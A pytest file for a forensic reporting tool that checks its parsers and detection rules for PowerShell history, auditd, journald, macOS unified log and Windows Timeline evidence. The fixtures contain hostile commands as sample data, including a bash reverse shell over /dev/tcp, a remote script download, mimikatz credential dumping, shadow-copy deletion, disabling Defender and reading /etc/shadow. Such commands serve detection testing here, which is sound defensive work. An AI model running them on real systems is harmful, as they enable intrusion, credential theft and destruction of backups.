"""New evidence sources of 0.12: PowerShell PSReadLine history, Linux auditd,
journald JSON, the macOS unified log and Windows Timeline (WxTCmd), each through
folder import (routing), the parser and the rules that read it."""

from __future__ import annotations

import csv
import json
import os
from datetime import datetime, timezone
from pathlib import Path

from dfir_reporter.detections.engine import DetectionConfig, run_all_detections
from dfir_reporter.ingest import import_folder
from dfir_reporter.models import Severity

EN = DetectionConfig(lang="en")
T0 = datetime(2026, 3, 2, 9, 0, tzinfo=timezone.utc)


def _source(result, name: str):
    return next(s for s in result.sources if s.filename == name)


def _titles(findings) -> list[str]:
    return [f.title for f in findings]


# --- PowerShell history ----------------------------------------------------------- #
def _history(tmp_path: Path, lines: list[str]) -> Path:
    folder = (tmp_path / "C" / "Users" / "bob" / "AppData" / "Roaming" / "Microsoft"
              / "Windows" / "PowerShell" / "PSReadLine")
    folder.mkdir(parents=True)
    path = folder / "ConsoleHost_history.txt"
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    stamp = T0.timestamp()
    os.utime(path, (stamp, stamp))
    return path


def test_powershell_history_is_read_with_its_honest_time(tmp_path: Path) -> None:
    _history(tmp_path, [
        "Get-ChildItem C:\\",
        "Invoke-WebRequest http://203.0.113.5/a.ps1 `",
        "  -OutFile C:\\Users\\Public\\a.ps1",
        "",
        "whoami /all",
    ])
    result = import_folder(tmp_path, case_id="c")
    source = _source(result, "ConsoleHost_history.txt")
    assert source.status == "imported" and source.source_type == "pshistory"
    events = result.events
    assert [e.raw["Line"] for e in events] == ["1", "2", "3"]
    assert "-OutFile" in events[1].raw["Command"] and "\n" in events[1].raw["Command"]
    assert {e.user for e in events} == {"bob"}
    assert {e.timestamp for e in events} == {T0}
    assert {e.timestamp_type for e in events} == {"history_file_modified"}
    assert "last-modified time" in events[0].raw["TimestampAssumption"]


def test_typed_commands_reach_the_command_rules_but_build_no_chain(tmp_path: Path) -> None:
    _history(tmp_path, [
        "Set-MpPreference -DisableRealtimeMonitoring $true",
        'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit',
        "vssadmin delete shadows /all /quiet",
        "net user /domain",
    ])
    events = import_folder(tmp_path, case_id="c").events
    for event in events:
        event.host = "WS07"
    findings = run_all_detections(events, EN)
    titles = " | ".join(_titles(findings))
    assert "Mimikatz" in titles                       # tool inventory from the command
    assert any("T1003.001" in f.mitre_techniques for f in findings)
    assert any("T1490" in f.mitre_techniques for f in findings)
    assert any("T1562.001" in f.mitre_techniques for f in findings)
    # No time per command: these must not be stitched into a timed storyline.
    assert not [f for f in findings if f.source_engine == "correlation"]


# --- Linux auditd ------------------------------------------------------------------ #
def _audit_lines() -> list[str]:
    hexcmd = "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1".encode().hex().upper()
    lines = [
        'type=SYSCALL msg=audit(1772442000.100:500): arch=c000003e syscall=59 success=yes '
        'exit=0 ppid=1 pid=2 auid=1000 uid=0 comm="bash" exe="/usr/bin/bash" key="exec"'
        '\x1dAUID="alice" UID="root"',
        f'type=EXECVE msg=audit(1772442000.100:500): argc=3 a0="bash" a1="-c" a2={hexcmd}',
        'type=CWD msg=audit(1772442000.100:500): cwd="/tmp"',
    ]
    for i in range(6):
        lines.append(
            f"type=USER_AUTH msg=audit(1772442{100 + i * 10}.000:{600 + i}): pid=9 uid=0 "
            "auid=4294967295 ses=4294967295 msg='op=PAM:authentication grantors=? "
            'acct="root" exe="/usr/sbin/sshd" hostname=203.0.113.7 addr=203.0.113.7 '
            "terminal=ssh res=failed'")
    lines += [
        "type=USER_LOGIN msg=audit(1772442200.000:700): pid=9 uid=0 auid=0 ses=3 "
        "msg='op=login id=0 exe=\"/usr/sbin/sshd\" hostname=203.0.113.7 addr=203.0.113.7 "
        "terminal=ssh res=success'",
        "type=USER_CMD msg=audit(1772442300.000:701): pid=10 uid=1000 auid=1000 ses=3 "
        f"msg='cwd=\"/home/alice\" cmd={'cat /etc/shadow'.encode().hex().upper()} "
        "exe=\"/usr/bin/sudo\" terminal=pts/0 res=success'",
        "type=ADD_USER msg=audit(1772442400.000:702): pid=11 uid=0 auid=1000 ses=3 "
        "msg='op=add-user acct=\"svc-backup\" exe=\"/usr/sbin/useradd\" res=success'",
        "type=USER_MGMT msg=audit(1772442401.000:703): pid=12 uid=0 auid=1000 ses=3 "
        "msg='op=add-user-to-group grp=\"sudo\" acct=\"svc-backup\" exe=\"/usr/sbin/usermod\" "
        "res=success'",
        "type=SERVICE_START msg=audit(1772442500.000:704): pid=1 uid=0 auid=4294967295 "
        "msg='unit=cron comm=\"systemd\" res=success'",
    ]
    return lines


def test_auditd_events_and_rules(tmp_path: Path) -> None:
    folder = tmp_path / "srv01" / "var" / "log" / "audit"
    folder.mkdir(parents=True)
    (folder / "audit.log").write_text("\n".join(_audit_lines()) + "\n", encoding="utf-8")
    result = import_folder(tmp_path, case_id="c")
    source = _source(result, "audit.log")
    assert source.source_type == "linux_audit" and source.status == "imported"
    by_type: dict = {}
    for event in result.events:
        by_type.setdefault(event.event_type, []).append(event)
    execve = by_type["Process Execution"][0]
    assert execve.raw["CommandLine"] == "bash -c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"
    assert execve.user == "alice" and execve.raw["Cwd"] == "/tmp"
    assert len(by_type["SSH Login Failure"]) == 6 and by_type["SSH Login Success"][0].user
    assert by_type["Sudo Command"][0].raw["Command"] == "cat /etc/shadow"
    assert by_type["User Created"][0].user == "svc-backup"
    assert by_type["Group Member Added"][0].raw["Group"] == "sudo"
    assert "Service" not in " ".join(by_type)              # filtered, not an event
    findings = run_all_detections(result.events, EN)
    techniques = {t for f in findings for t in f.mitre_techniques}
    assert {"T1059.004", "T1003.008", "T1110", "T1098"} <= techniques
    revshell = next(f for f in findings if "T1059.004" in f.mitre_techniques)
    assert revshell.severity is Severity.HIGH


def test_auditd_logins_are_not_counted_twice_next_to_auth_log(tmp_path: Path) -> None:
    from dfir_reporter.detections.unix import detect_ssh_credential_attacks
    from dfir_reporter.parsers.linux_audit_parser import parse_linux_audit
    from dfir_reporter.parsers.unix_parser import parse_linux_auth_log

    audit = tmp_path / "audit.log"
    audit.write_text("\n".join(_audit_lines()) + "\n", encoding="utf-8")
    auth = tmp_path / "auth.log"
    auth.write_text("".join(
        f"2026-03-02T09:{i:02d}:00+00:00 srv01 sshd[9]: Failed password for root from "
        "203.0.113.7 port 50000 ssh2\n" for i in range(6)), encoding="utf-8")
    audit_events = parse_linux_audit(audit)
    for event in audit_events:
        event.host = "srv01"
    findings = detect_ssh_credential_attacks(parse_linux_auth_log(auth) + audit_events, EN)
    assert len(findings) == 1 and len(findings[0].supporting_events) == 6


# --- journald ------------------------------------------------------------------------ #
def test_journald_export_keeps_authentication_records(tmp_path: Path) -> None:
    def record(second: int, ident: str, message: str, facility: str = "10") -> str:
        return json.dumps({"__REALTIME_TIMESTAMP": str(int((T0.timestamp() + second) * 1e6)),
                           "_HOSTNAME": "web01", "SYSLOG_IDENTIFIER": ident, "_PID": "77",
                           "SYSLOG_FACILITY": facility, "MESSAGE": message})
    lines = [record(i * 20, "sshd", "Failed password for invalid user admin from "
                    "198.51.100.4 port 4242 ssh2") for i in range(6)]
    lines.append(record(200, "kernel", "eth0: link up", facility="0"))
    lines.append(record(210, "sshd", "Accepted password for admin from 198.51.100.4 port 4243 ssh2"))
    (tmp_path / "journal.json").write_text("\n".join(lines) + "\n", encoding="utf-8")
    result = import_folder(tmp_path, case_id="c")
    source = _source(result, "journal.json")
    assert source.tool == "Linux journald export" and source.normalized_records == 7
    assert {e.host for e in result.events} == {"web01"}
    assert {e.raw["SourceFormat"] for e in result.events} == {"journald"}
    findings = run_all_detections(result.events, EN)
    assert any("SSH" in f.title for f in findings)


# --- macOS unified log ------------------------------------------------------------------ #
def test_macos_unified_log_ssh_sudo_and_screen_sharing(tmp_path: Path) -> None:
    def record(second: int, program: str, message: str) -> str:
        stamp = datetime.fromtimestamp(T0.timestamp() + second, tz=timezone.utc)
        return json.dumps({"timestamp": stamp.strftime("%Y-%m-%d %H:%M:%S.000000+0000"),
                           "processImagePath": f"/usr/sbin/{program}", "processID": 51,
                           "eventMessage": message, "subsystem": "", "messageType": "Default"})
    lines = [record(i * 15, "screensharingd", "Authentication: FAILED :: User Name: admin :: "
                    "Viewer Address: 203.0.113.50 :: Type: DH") for i in range(6)]
    lines.append(record(100, "screensharingd", "Authentication: SUCCEEDED :: User Name: admin "
                        ":: Viewer Address: 203.0.113.50 :: Type: DH"))
    lines.append(record(120, "sudo", "   admin : TTY=ttys001 ; PWD=/Users/admin ; USER=root ; "
                        "COMMAND=/bin/chmod u+s /tmp/x"))
    lines.append(record(130, "WindowServer", "display reconfigured"))
    lines.append(json.dumps({"count": 9, "finished": 1}))
    (tmp_path / "unified.ndjson").write_text("\n".join(lines) + "\n", encoding="utf-8")
    result = import_folder(tmp_path, case_id="c")
    source = _source(result, "unified.ndjson")
    assert source.source_type == "macos_log" and source.normalized_records == 8
    assert {e.source_artifact for e in result.events} == {"macOSLog"}
    for event in result.events:
        event.host = "MBP-01"
    findings = run_all_detections(result.events, EN)
    screen = [f for f in findings if "Screen Sharing" in f.title]
    assert screen and screen[0].severity is Severity.HIGH          # failures then success
    assert any("T1548.001" in f.mitre_techniques for f in findings)  # chmod u+s via sudo


# --- Windows Timeline (WxTCmd) -------------------------------------------------------------- #
def test_wxtcmd_activity_is_execution_evidence(tmp_path: Path) -> None:
    path = tmp_path / "20260302_Activity.csv"
    with open(path, "w", newline="", encoding="utf-8") as handle:
        writer = csv.writer(handle)
        writer.writerow(["Id", "ActivityTypeOrg", "ActivityType", "Executable", "DisplayText",
                         "ContentInfo", "StartTime", "EndTime", "Duration", "PlatformDeviceId"])
        writer.writerow(["1", "5", "ExecuteOpen", r"C:\Users\bob\Downloads\mimikatz.exe",
                         "mimikatz", "", "2026-03-02 09:00:00", "2026-03-02 09:05:00",
                         "00:05:00", "dev"])
        writer.writerow(["2", "6", "InFocus", "Microsoft.Windows.Explorer", "Downloads", "",
                         "2026-03-02 09:01:00", "", "", "dev"])
    result = import_folder(tmp_path, case_id="c")
    source = _source(result, path.name)
    assert source.source_type == "windows_timeline" and source.normalized_records == 2
    for event in result.events:
        event.host = "WS07"
    findings = run_all_detections(result.events, EN)
    tool = next(f for f in findings if "Mimikatz" in f.title)
    assert tool.severity is Severity.HIGH                    # executed, not only present
